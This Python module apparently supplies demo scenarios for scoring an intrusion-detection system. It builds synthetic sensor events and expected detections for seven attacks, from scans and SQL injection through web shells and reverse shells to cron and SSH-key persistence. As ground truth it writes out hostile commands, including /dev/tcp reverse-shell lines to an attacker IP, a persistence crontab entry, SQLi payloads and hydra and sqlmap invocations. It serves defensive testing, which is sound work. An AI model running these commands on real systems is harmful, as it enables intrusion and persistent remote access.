"""The seven demo scenarios: the events each produces (hostsensor wire format) and the ground
truth the judge scores against. Kept self-contained — a demo tool, not a test — but the events
mirror exactly what the hostsensor parser emits (see app/sentinel + tests/test_airsec_sentinel)."""
from __future__ import annotations

import itertools
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from urllib.parse import unquote_plus

HOST = 'target'
ATTACKER = '172.28.0.30'

# Each Sentinel rule maps to one ATT&CK technique; the judge uses this to match a detection to a step.
RULE_TECHNIQUE: dict[str, str] = {
    'sentinel.recon': 'T1595',
    'sentinel.bruteforce': 'T1110',
    'sentinel.bruteforce_success': 'T1110',
    'sentinel.web_attack': 'T1190',
    'sentinel.web_exec': 'T1505.003',
    'sentinel.webshell': 'T1505.003',
    'sentinel.web_exec_process': 'T1059',
    'sentinel.reverse_shell': 'T1059',
    'sentinel.c2_connection': 'T1071',
    'sentinel.persistence_cron': 'T1053.003',
    'sentinel.persistence_ssh_key': 'T1098.004',
    'sentinel.incident': 'T1595',  # the slow chain starts as recon; the incident rule caps it
}

_ids = itertools.count(1)


def _wire(action: str, at: datetime, *, actor: str = '', entity: str = HOST, **fields) -> dict:
    """One event in the hostsensor ingest batch shape: {id, ts, action, actor, entity, host, fields}."""
    fields.setdefault('host', HOST)
    return {'id': f'atk{next(_ids)}', 'ts': at.isoformat(), 'action': action, 'actor': actor, 'entity': entity,
            'host': HOST, 'title': action, 'fields': fields}


def _web(at, path, status=200, ip=ATTACKER, query='', ua='curl/8.5.0', method='GET'):
    return _wire('web.request', at, actor=ip, src_ip=ip, method=method, path=path, query=query,
                 decoded_query=unquote_plus(query), status=status, user_agent=ua)


def _proc(at, pid, cmdline, *, user='www-data', name='sh', exe='/usr/bin/dash', shell=True, parent='php-fpm8.2'):
    return _wire('process.exec', at, actor=user, entity=f'{HOST}:{pid}:{exe}', pid=pid, user=user, name=name, exe=exe,
                 cmdline=cmdline, is_shell=shell, parent_name=parent, parent_user='www-data')


def _fmod(at, path, *, label, change='created', owner='www-data', ext='', added=None):
    return _wire('file.modify', at, actor=owner, entity=path, path=path, change=change, label=label, owner=owner,
                 extension=ext, added_lines=added or [])


@dataclass
class Step:
    """One ground-truth step: what the attacker did and what the Sentinel is expected to do about it."""
    label: str
    technique: str
    target: str
    command: str
    offset: float               # seconds from scenario start (documentary)
    primary: bool = True        # scored for coverage (sub-steps that carry no detection are not)
    expect_level: int = 0
    expect_rules: list[str] = field(default_factory=list)
    expect_actions: list[str] = field(default_factory=list)


@dataclass
class Scenario:
    number: int
    name: str
    steps: list[Step]
    build: object               # callable(t0) -> list[wire events]


def _scn(number, name, steps, build):
    return Scenario(number=number, name=name, steps=steps, build=build)


# ---------------------------------------------------------------- the seven scenarios

def _s1(t0, ip=ATTACKER):
    ev = [_web(t0 + timedelta(milliseconds=50 * i), f'/dir{i}', 404, ip=ip, ua='gobuster/3.6') for i in range(60)]
    ev += [_wire('web.error', t0 + timedelta(seconds=3), actor=ip, src_ip=ip, level='error', path='/admin')]
    return ev


def _s2(t0, ip=ATTACKER):
    return [_wire('auth.ssh.login.failed', t0 + timedelta(milliseconds=300 * i), actor=ip, src_ip=ip, user='root',
                  method='password') for i in range(40)]


def _s3(t0, ip=ATTACKER):
    ua = 'sqlmap/1.8.11#stable (https://sqlmap.org)'
    ev = [_web(t0, '/robots.txt', 404, ip=ip, ua=ua),
          _web(t0, '/vulnerabilities/sqli/', 200, ip=ip, query='id=1&Submit=Submit', ua=ua)]
    payloads = ["id=1%27%20OR%20%271%27%3D%271&Submit=Submit",
                'id=1%20UNION%20ALL%20SELECT%20NULL%2CNULL--%20-&Submit=Submit',
                'id=1%27%20AND%20SLEEP%285%29--%20-&Submit=Submit'] * 6
    ev += [_web(t0 + timedelta(milliseconds=100 * i), '/vulnerabilities/sqli/', 200, ip=ip, query=q, ua=ua)
           for i, q in enumerate(payloads)]
    return ev


def _s4(t0, ip=ATTACKER):
    return [
        _web(t0, '/vulnerabilities/upload/', 200, ip=ip, method='POST'),
        _fmod(t0 + timedelta(seconds=1), '/var/www/html/hackable/uploads/shell.php', label='webroot', ext='.php'),
        _web(t0 + timedelta(seconds=2), '/hackable/uploads/shell.php', 200, ip=ip, query='cmd=id'),
        _proc(t0 + timedelta(seconds=2), 4242, 'sh -c sleep 300'),
        _web(t0 + timedelta(seconds=3), '/hackable/uploads/shell.php', 200, ip=ip, query='cmd=whoami'),
    ]


def _s5(t0, ip=ATTACKER):
    cmd = f'bash -c bash -i >& /dev/tcp/{ip}/4444 0>&1'
    return [
        _proc(t0, 5100, f'sh -c ping -c 1 127.0.0.1; {cmd}'),
        _proc(t0 + timedelta(seconds=1), 5102, 'bash -i', name='bash', exe='/usr/bin/bash'),
        _wire('net.connect.outbound', t0 + timedelta(seconds=2), actor='www-data', entity=ip, dst_ip=ip, dst_port=4444,
              pid=5102, exe='/usr/bin/bash', process_name='bash', user='www-data', is_shell=True),
    ]


def _s6(t0, ip=ATTACKER):
    line = f'* * * * * /bin/bash -c "bash -i >& /dev/tcp/{ip}/4445 0>&1"'
    key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyMaterialForTheAirSecDemoOnly000000 attacker@kali'
    return [
        _fmod(t0, '/var/spool/cron/crontabs/www-data', label='cron', added=[line]),
        _fmod(t0 + timedelta(seconds=3), '/var/www/.ssh/authorized_keys', label='ssh_keys', added=[key]),
        _wire('auth.ssh.key.added', t0 + timedelta(seconds=3), actor='www-data', entity='/var/www/.ssh/authorized_keys',
              path='/var/www/.ssh/authorized_keys', account='www-data', owner='www-data', key_fingerprint='SHA256:abc',
              key_line=key),
    ]


def _s7(t0, ip='172.28.0.31'):
    ev = [_web(t0 + timedelta(seconds=20 * i), f'/old{i}', 404, ip=ip, ua='Mozilla/5.0') for i in range(5)]
    t2 = t0 + timedelta(minutes=6)
    ev += [_web(t2, '/vulnerabilities/upload/', 200, ip=ip, method='POST')]
    t3 = t2 + timedelta(minutes=3)
    ev += [_web(t3, '/hackable/uploads/note.php', 200, ip=ip, query='c=whoami')]
    t4 = t3 + timedelta(minutes=5)
    line = f'* * * * * /bin/bash -c "bash -i >& /dev/tcp/{ip}/4445 0>&1"'
    ev += [_fmod(t4, '/var/spool/cron/crontabs/www-data', label='cron', added=[line])]
    return ev


SCENARIOS: dict[int, Scenario] = {
    1: _scn(1, 'Port and directory scan', [
        Step('Port + directory scan from one address', 'T1595', ATTACKER,
             'nmap -sV target && gobuster dir -u http://target -w common.txt', 0.0,
             expect_level=1, expect_rules=['sentinel.recon'], expect_actions=['host.firewall.rate_limit_ip'])], _s1),
    2: _scn(2, 'SSH password brute force', [
        Step('Series of failed SSH logins', 'T1110', ATTACKER,
             'hydra -l root -P rockyou.txt ssh://target', 0.0,
             expect_level=1, expect_rules=['sentinel.bruteforce'], expect_actions=['host.firewall.block_ip'])], _s2),
    3: _scn(3, 'SQL injection in DVWA', [
        Step('SQLi signatures in web requests', 'T1190', ATTACKER,
             'sqlmap -u "http://target/vulnerabilities/sqli/?id=1" --batch', 0.0,
             expect_level=2, expect_rules=['sentinel.web_attack'], expect_actions=['host.firewall.block_ip'])], _s3),
    4: _scn(4, 'Web shell upload and command execution', [
        Step('Script dropped in web root, then run as www-data', 'T1505.003', '/var/www/html/hackable/uploads/shell.php',
             'curl -F file=@shell.php http://target/vulnerabilities/upload/ && curl "http://target/hackable/uploads/shell.php?cmd=id"',
             0.0, expect_level=3, expect_rules=['sentinel.webshell', 'sentinel.web_exec_process'],
             expect_actions=['host.file.quarantine', 'host.process.suspend'])], _s4),
    5: _scn(5, 'Reverse shell', [
        Step('Shell holds an outbound connection', 'T1059', ATTACKER,
             'bash -i >& /dev/tcp/172.28.0.30/4444 0>&1', 0.0,
             expect_level=3, expect_rules=['sentinel.reverse_shell'],
             expect_actions=['host.process.suspend', 'host.firewall.block_ip'])], _s5),
    6: _scn(6, 'Persistence via cron and SSH key', [
        Step('crontab entry added', 'T1053.003', '/var/spool/cron/crontabs/www-data',
             'echo "* * * * * ..." >> /var/spool/cron/crontabs/www-data', 0.0,
             expect_level=3, expect_rules=['sentinel.persistence_cron'], expect_actions=['host.cron.disable_entry']),
        Step('key added to authorized_keys', 'T1098.004', '/var/www/.ssh/authorized_keys',
             'echo "ssh-ed25519 ..." >> /var/www/.ssh/authorized_keys', 3.0,
             expect_level=3, expect_rules=['sentinel.persistence_ssh_key'], expect_actions=['host.ssh.revoke_key'])], _s6),
    7: _scn(7, 'Full slow chain 1 -> 4 -> 6 with pauses', [
        Step('Quiet recon, upload and cron minutes apart — caught only by accumulated risk', 'T1595', '172.28.0.31',
             'gobuster (slow) ; sleep 6m ; curl upload ; sleep 3m ; cmd ; sleep 5m ; cron', 0.0,
             expect_level=3, expect_rules=['sentinel.incident', 'sentinel.web_exec', 'sentinel.persistence_cron'],
             expect_actions=['host.cron.disable_entry'])], _s7),
}


# Reversible safety actions the defense may always take on any level-3 incident; never counted as 'extra'.
# Note: host.process.kill is deliberately absent — it is irreversible and must never run autonomously.
LEGIT_SAFETY: set[str] = {'host.forensics.snapshot'}


def all_actions() -> set[str]:
    """Every action the defense may legitimately take — anything else it does is 'extra'."""
    return LEGIT_SAFETY | {a for scn in SCENARIOS.values() for st in scn.steps for a in st.expect_actions}


def primary_steps(scn: Scenario) -> list[Step]:
    return [s for s in scn.steps if s.primary]
